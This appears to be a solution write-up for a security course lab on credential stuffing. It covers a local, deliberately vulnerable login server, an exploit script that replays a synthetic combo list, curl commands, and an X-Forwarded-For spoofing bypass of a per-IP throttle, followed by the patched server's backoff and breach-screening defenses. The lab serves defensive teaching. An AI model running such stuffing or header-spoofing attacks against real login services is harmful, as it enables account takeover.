# Solution — Lab 18b Credential stuffing, and the throttles that stop it

> **Spoiler warning.** This is the full answer. Try LAB.md steps 1–3 and the two hints first, especially designing the throttle yourself.
>
> **Time to follow along:** 25–40 min · **Where to run it:** `modules/18-offensive-ops-red-team/labs/credential-stuffing/`, any OS with Python 3.9+ and `curl`. The server binds to `127.0.0.1:21020` only. All credentials are synthetic (`example.com`/`example.org`, obviously fake passwords).

---

## 1. The bug in one paragraph

`vulnerable/server.py`'s `/login` handler does exactly one thing: `if stored is not None and hmac.compare_digest(_h(pw), stored)` → 200 with a session, else 401. There's no limit on how many attempts a client may make, no per-IP or per-account counter, and no check of whether a password is already public. `/register` happily stores any password, including `password`. So an attacker with a combo list from someone else's breach can replay it as fast as the network allows. `victim@example.com` reused `hunter2-breached`, which is line 20 of the synthetic combo list (`data/leaked_credentials.txt`), and the attacker confirms it on the 20th request, well inside a 25-request budget. No password was "guessed"; the weakness is unlimited attempts plus a reused, already-breached password.

## 2. Background you need

* **Weak and stuffed credentials** (module README [§4.3](../../README.md#43-weak-and-stuffed-credentials)): stuffing replays real `email:password` pairs from another site's breach; spraying tries one common password across many accounts. ATT&CK T1110 (Brute Force: .004 is Credential Stuffing). The primary control is MFA; then breached-password screening (NIST SP 800-63B) and throttling.
* **Why a per-account limit barely helps against stuffing** (LAB.md Hint 1): each request uses a *different* username, so no single account accumulates failures. The source (IP, ASN, device) is what repeats.
* **Exponential backoff:** after N free failures, each further failure doubles the lockout (2 s, 4 s, 8 s, …). A user who mistypes a few times barely notices; a script making thousands of attempts is slowed to uselessness.
* **Request budget.** Real attackers have finite proxies, time and tolerance for being throttled. The exploit models that with a 25-request budget: a defense wins if it pushes the valid pair out of budget.

The two outcomes:

```
 vulnerable (no limits)                      patched (per-IP backoff + breach check)
 req  1 nobody1@... password    401          req 1-5  401                    (free attempts)
 req  2 nobody2@... 123456      401          req 5    -> lock 2 s
 ...                                         req 6+   429 Retry-After: 2     (locked; every request
 req 20 victim@...  hunter2-... 200 ✓                                         refreshes nothing, just bounces)
 => session obtained                         req 25   budget spent, victim's line never tested
                                             and even if tested: 403 "reset required"
```

## 3. Step-by-step walkthrough

All commands run from the lab directory:

```bash
cd modules/18-offensive-ops-red-team/labs/credential-stuffing
```

### Step 1. Read the data and the server (LAB.md step 1)

`data/leaked_credentials.txt` has 30 synthetic pairs after the comment header. The one that also works here is line 20 of the pairs:

```
nobody1@example.com:password
nobody2@example.com:123456
...
nobody19@example.org:shadow-synthetic
victim@example.com:hunter2-breached
nobody20@example.com:master-fake
...
```

`data/breached_passwords.txt` is a synthetic breach corpus (15 passwords) that includes `hunter2-breached`. What limits attempts in `vulnerable/server.py`? Nothing:

```python
if path == "/login":
    stored = USERS.get(user)
    if stored is not None and hmac.compare_digest(_h(pw), stored):
        # no throttle, no breach check: a correct guess always wins
        self._json(200, {"ok": True, "session": ...})
    else:
        self._json(401, {"error": "invalid credentials"})
```

One good property worth keeping: the response is the same `401 {"error": "invalid credentials"}` for an unknown user and for a wrong password, so the login doesn't tell an attacker which emails have accounts.

### Step 2. Start the vulnerable server and stuff it (LAB.md step 2)

```bash
python3 vulnerable/server.py 21020 &
```

```
[vulnerable] listening on http://127.0.0.1:21020
```

Note the PID (`echo $!`).

```bash
python3 exploit/exploit.py 21020
```

```
[20/25] VALID PAIR FOUND: victim@example.com (combo line 20) session=sess-ffbe8cff4f9f8d8b
EXPLOIT SUCCEEDED
```

Twenty requests, one session. With a smaller budget the same attack fails, which shows what the "budget" means:

```bash
python3 exploit/exploit.py 21020 --budget 10
```

```
spent 10 requests, 0 throttled (429), no session obtained within budget
EXPLOIT FAILED
```

Note `0 throttled`: the server never pushed back. A real combo list has millions of lines, so the attacker's budget is the only limit.

Enumeration check by hand (same response for a real and a non-existent account):

```bash
curl -s -w ' [%{http_code}]\n' -d 'username=victim@example.com&password=wrong' http://127.0.0.1:21020/login
curl -s -w ' [%{http_code}]\n' -d 'username=nobody@example.com&password=wrong' http://127.0.0.1:21020/login
curl -s -w ' [%{http_code}]\n' -d 'username=x@example.com&password=password' http://127.0.0.1:21020/register
```

```
{"error": "invalid credentials"} [401]
{"error": "invalid credentials"} [401]
{"ok": true} [201]
```

The last line: registration accepts `password`, the most breached password there is.

Stop the server: `kill <PID>`.

### Step 3. Start the patched server and stuff it again (LAB.md step 4)

```bash
python3 patched/server.py 21020 &
python3 exploit/exploit.py 21020
```

```
[patched] listening on http://127.0.0.1:21020
spent 25 requests, 20 throttled (429), no session obtained within budget
EXPLOIT FAILED
```

Five real attempts (combo lines 1–5), then 20 bounces off `429`. The victim's line 20 was never even tested.

What the attacker sees once locked:

```bash
curl -s -i -H 'X-Forwarded-For: 203.0.113.77' \
  -d 'username=victim@example.com&password=hunter2-breached' http://127.0.0.1:21020/login | grep -i -e '^HTTP' -e retry-after -e error
```

```
HTTP/1.1 429 Too Many Requests
Retry-After: 2
{"error": "too many attempts", "retry_after": 2.0}
```

`203.0.113.77` is the exploit's synthetic source IP (it sets `X-Forwarded-For`). The lock is 2 s after the 5th failure, doubling with each further failure (4, 8, 16 s … capped at 1 hour). Rejected `429` requests don't count as failures or extend the lock; only real failed checks do.

The backoff from a fresh IP, step by step:

```bash
for i in 1 2 3 4 5 6 7; do
  curl -s -o /dev/null -w "try $i: %{http_code}\n" -H 'X-Forwarded-For: 192.0.2.99' \
    -d "username=nobody$i@example.com&password=x" http://127.0.0.1:21020/login
done
```

```
try 1: 401
try 2: 401
try 3: 401
try 4: 401
try 5: 401
try 6: 429
try 7: 429
```

### Step 4. The second layer: breached-password screening

Now pretend the attacker beat the throttle (for example, from a clean IP) and reached the victim's line:

```bash
curl -s -w ' [%{http_code}]\n' -H 'X-Forwarded-For: 192.0.2.150' \
  -d 'username=victim@example.com&password=hunter2-breached' http://127.0.0.1:21020/login
```

```
{"error": "password reset required (compromised credential)"} [403]
```

The password is correct, but it's in the breach corpus, so no session is issued. The user is told to reset. Registration refuses breached passwords too (the check is case-insensitive):

```bash
curl -s -w ' [%{http_code}]\n' -H 'X-Forwarded-For: 192.0.2.151' \
  -d 'username=bob@example.com&password=Password1' http://127.0.0.1:21020/register
```

```
{"error": "password appears in a breach corpus; choose another"} [422]
```

### Step 5. Show the layers are independent

The patched server keys its per-IP throttle on `X-Forwarded-For`, which any client can set. A script that sends a **different** spoofed `X-Forwarded-For` on each of the 25 combo requests (the same thing residential-proxy rotation achieves for real) produced:

```
request 20: victim@example.com -> 403 {'error': 'password reset required (compromised credential)'}
status counts: {401: 24, 403: 1}
```

No `429` at all: the per-IP throttle was bypassed completely, and the per-account throttle never triggers because every username is different. The attack still failed, because the breach check refused the session. That's defense in depth working as designed, and it's also a warning: see section 5 about trusting `X-Forwarded-For` and the 403 oracle.

### Step 6. A real user still works

```bash
python3 exploit/exploit.py 21020 --legit
```

On a **freshly started** patched server:

```
[legit] strong-password user registered and logged in fine
EXPLOIT SUCCEEDED
```

If you run `--legit` on the same server right after the stuffing run, you get:

```
[legit] login -> 429 {'error': 'too many attempts', 'retry_after': 1.8}
EXPLOIT FAILED
```

because `exploit.py` sends the attacker's `X-Forwarded-For: 203.0.113.77` for `--legit` too, and that IP is still locked. Restart the server (or wait for the lock to expire) and run it again. `test.sh` starts a new server for every run, so it isn't affected.

Stop the server: `kill <PID>`.

## 4. The exploit, explained line by line

`exploit/exploit.py`:

```python
ATTACKER_IP = "203.0.113.77"  # TEST-NET-3, synthetic
...
req.add_header("X-Forwarded-For", ATTACKER_IP)
```
All requests claim one synthetic source, modelling a single attacking host (the server trusts this header, as an app behind a load balancer would).

```python
def load_combo():
    ...
        if not line or line.startswith("#") or ":" not in line: continue
        u, p = line.split(":", 1)
```
Parses `email:password` lines. `split(":", 1)` keeps any `:` inside the password.

```python
for i, (u, p) in enumerate(pairs, 1):
    if spent >= budget: break
    status, body = _post(port, "/login", {"username": u, "password": p})
    spent += 1
    if status == 200 and body.get("ok"):
        print(f"[{spent}/{budget}] VALID PAIR FOUND: ..."); print("EXPLOIT SUCCEEDED"); return 0
    if status == 429: throttled += 1
```
Every request costs budget, including ones that bounce off `429`. This exploit is deliberately "dumb": it doesn't wait for `Retry-After` (Stretch goal 1 makes it smart and measures how expensive that gets). Only a `200` with `"ok": true` counts as success; a `403` doesn't.

```python
def legit(port) -> int:
    user, pw = "newcomer@example.com", "9Qw!zXr2_Lm7vBpT"
    s1, _ = _post(port, "/register", ...)   # 201 or 409 accepted
    s2, body = _post(port, "/login", ...)
```
The functional check: a strong, unique password must register and log in. A fix that locks everyone out isn't a fix.

## 5. The fix, explained

Vulnerable vs patched `/login`:

```diff
 if path == "/login":
+    with _lock:
+        rem = max(_check_locked(_state_ip, ip), _check_locked(_state_acct, user))
+        if rem > 0:
+            self._json(429, {"error": "too many attempts", "retry_after": round(rem, 1)},
+                       extra=[("Retry-After", str(int(rem) + 1))])
+            return
     stored = USERS.get(user)
-    if stored is not None and hmac.compare_digest(_h(pw), stored):
+    ok = stored is not None and hmac.compare_digest(_h(pw), stored)
+    if ok and pw.lower() in BREACHED:
+        with _lock:
+            _record_fail(_state_ip, ip); _record_fail(_state_acct, user)
+        self._json(403, {"error": "password reset required (compromised credential)"})
+        return
+    if ok:
+        with _lock:
+            _record_success(_state_ip, ip); _record_success(_state_acct, user)
         self._json(200, {"ok": True, "session": ...})
     else:
+        with _lock:
+            _record_fail(_state_ip, ip); _record_fail(_state_acct, user)
         self._json(401, {"error": "invalid credentials"})
```

and in `/register`: `if pw.lower() in BREACHED: 422`.

The backoff function:

```python
THRESHOLD = 5; BASE_BACKOFF = 2.0; MAX_BACKOFF = 3600.0; WINDOW = 900.0
def _record_fail(table, key):
    st["fails"] = [t for t in st["fails"] if now - t < WINDOW] + [now]   # sliding 15-min window
    over = len(st["fails"]) - THRESHOLD
    if over >= 0:
        st["locked_until"] = now + min(MAX_BACKOFF, BASE_BACKOFF * (2 ** over))
```

Failure 5 → locked 2 s; failure 6 → 4 s; failure 7 → 8 s; … capped at 1 hour. Failures older than 15 minutes drop out.

| Defense | Hole it closes |
|---|---|
| per-IP backoff (`_state_ip`) | one source spraying a combo list (the stuffing case) |
| per-account backoff (`_state_acct`) | many sources hammering one account (targeted brute force) |
| breach check at login → 403, no session | a correct but publicly known password is not a credential any more |
| breach check at registration → 422 | users can't choose a known-breached password in the first place |
| `_record_success` clears both counters | a user who finally types it right isn't penalised later |
| `threading.Lock` around state | `ThreadingHTTPServer` handles requests concurrently; no race to sneak extra attempts in |
| identical `401` for unknown user and wrong password (kept) | no account enumeration through the normal failure path |

**What it still does NOT cover:**

* **Spoofable `X-Forwarded-For`.** The patched server trusts the header from any client, so rotating it bypasses the per-IP throttle entirely (Step 5). In production, take the client IP only from your own load balancer (trust `X-Forwarded-For` only when the TCP peer is the LB, and use the right-most untrusted hop), and throttle per ASN, device fingerprint and globally too.
* **Distributed, low-and-slow stuffing** with genuinely different IPs (residential proxies) has the same effect. Answers: IP/ASN reputation, velocity across all accounts, CAPTCHA or proof-of-work when risk is high.
* **The 403 is an oracle.** `403 "password reset required"` is only returned when the password is **correct**, so an attacker learns the pair is valid even without a session, and can try it on other sites. Safer: return the same `401` to the client and send the reset notice out of band (email to the account owner).
* **Lockout as DoS.** A per-account limit lets anyone lock a victim out on purpose. This one is lenient (short, exponential, clears on success); avoid hard lockouts.
* **The corpus is tiny.** Real screening uses Pwned Passwords (k-anonymity range API, Stretch goal 3) or a large offline hash set.
* **The real fix is MFA**, ideally phishing-resistant (passkeys/WebAuthn). A correct password alone stops being enough.

## 6. Verify

```bash
bash test.sh
```

```
== stuffing vs vulnerable ==
[20/25] VALID PAIR FOUND: victim@example.com (combo line 20) session=sess-ffbe8cff4f9f8d8b
EXPLOIT SUCCEEDED
== stuffing vs patched ==
spent 25 requests, 20 throttled (429), no session obtained within budget
EXPLOIT FAILED
== functional check vs patched (real user) ==
[legit] strong-password user registered and logged in fine
EXPLOIT SUCCEEDED
PASS: stuffing succeeds on vulnerable, is blocked on patched, real login still works
```

`test.sh` starts a fresh server for each of the three runs on port 21020 (override with `PORT=...`) and kills it afterwards. Make sure no server of yours is still on that port.

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `test.sh` shows `FAIL: vulnerable=1 ...` with `throttled (429)` in the vulnerable section | a patched server you started by hand still holds port 21020 | `pgrep -af "server.py 21020"`, `kill <pid>`, rerun; or `PORT=21021 bash test.sh` |
| `--legit` prints `login -> 429` | run on the same server right after stuffing; `--legit` uses the same locked IP | restart the server or wait for the lock (seconds) |
| `OSError: [Errno 98] Address already in use` (macOS `Errno 48`) | port busy | stop the old server |
| your throttle never fires | you keyed it on username only | stuffing uses a new username each time; key on the client IP (and ASN/device) |
| your throttle locks the legit user | you counted `429` rejections as failures, or never cleared on success | count only real failed checks; clear counters on success |
| `--legit` gets `422` at registration | your breach list includes the legit password, or you check substrings | exact match against the corpus (case-insensitive) |
| victim gets `200` on your patched server | breach check only at registration | the victim's password predates the check; also screen at login |

## 8. Check your understanding

1. Why does a per-account lockout do almost nothing against credential stuffing?
<details><summary>Answer</summary>
Each request tries a different username from the combo list, so no account sees more than one failure. The thing that repeats is the source (IP, ASN, device, TLS fingerprint), so that's what the throttle must key on.
</details>

2. The patched server returns 403 for the victim's correct password. What does that leak, and how would you avoid it?
<details><summary>Answer</summary>
It confirms the password is correct (wrong passwords get 401), so the attacker learns a valid pair they can use on other sites. Return the same 401 as any failure and notify the real user out of band (email) that their password must be reset.
</details>

3. In Step 5 the spoofed `X-Forwarded-For` defeated the per-IP throttle. Why did the attack still fail, and what's the production fix for the header?
<details><summary>Answer</summary>
The breach check refused a session for the one correct pair. For the header: only trust <code>X-Forwarded-For</code> values added by your own load balancer (check that the TCP peer is the LB, take the right-most untrusted entry), and add throttles that don't depend on IP at all (global velocity, device signals, challenges).
</details>

4. Why exponential backoff instead of a fixed 15-minute lockout after 5 failures?
<details><summary>Answer</summary>
A real user who mistypes a few times waits seconds, not 15 minutes, so support tickets and DoS-by-lockout are smaller. A script that keeps going faces 2, 4, 8, 16 … seconds per attempt, which quickly makes a large list uneconomic from one source.
</details>

5. What single control makes this whole attack class mostly irrelevant?
<details><summary>Answer</summary>
MFA, ideally phishing-resistant (passkeys/WebAuthn). A stolen or reused password alone no longer logs anyone in.
</details>
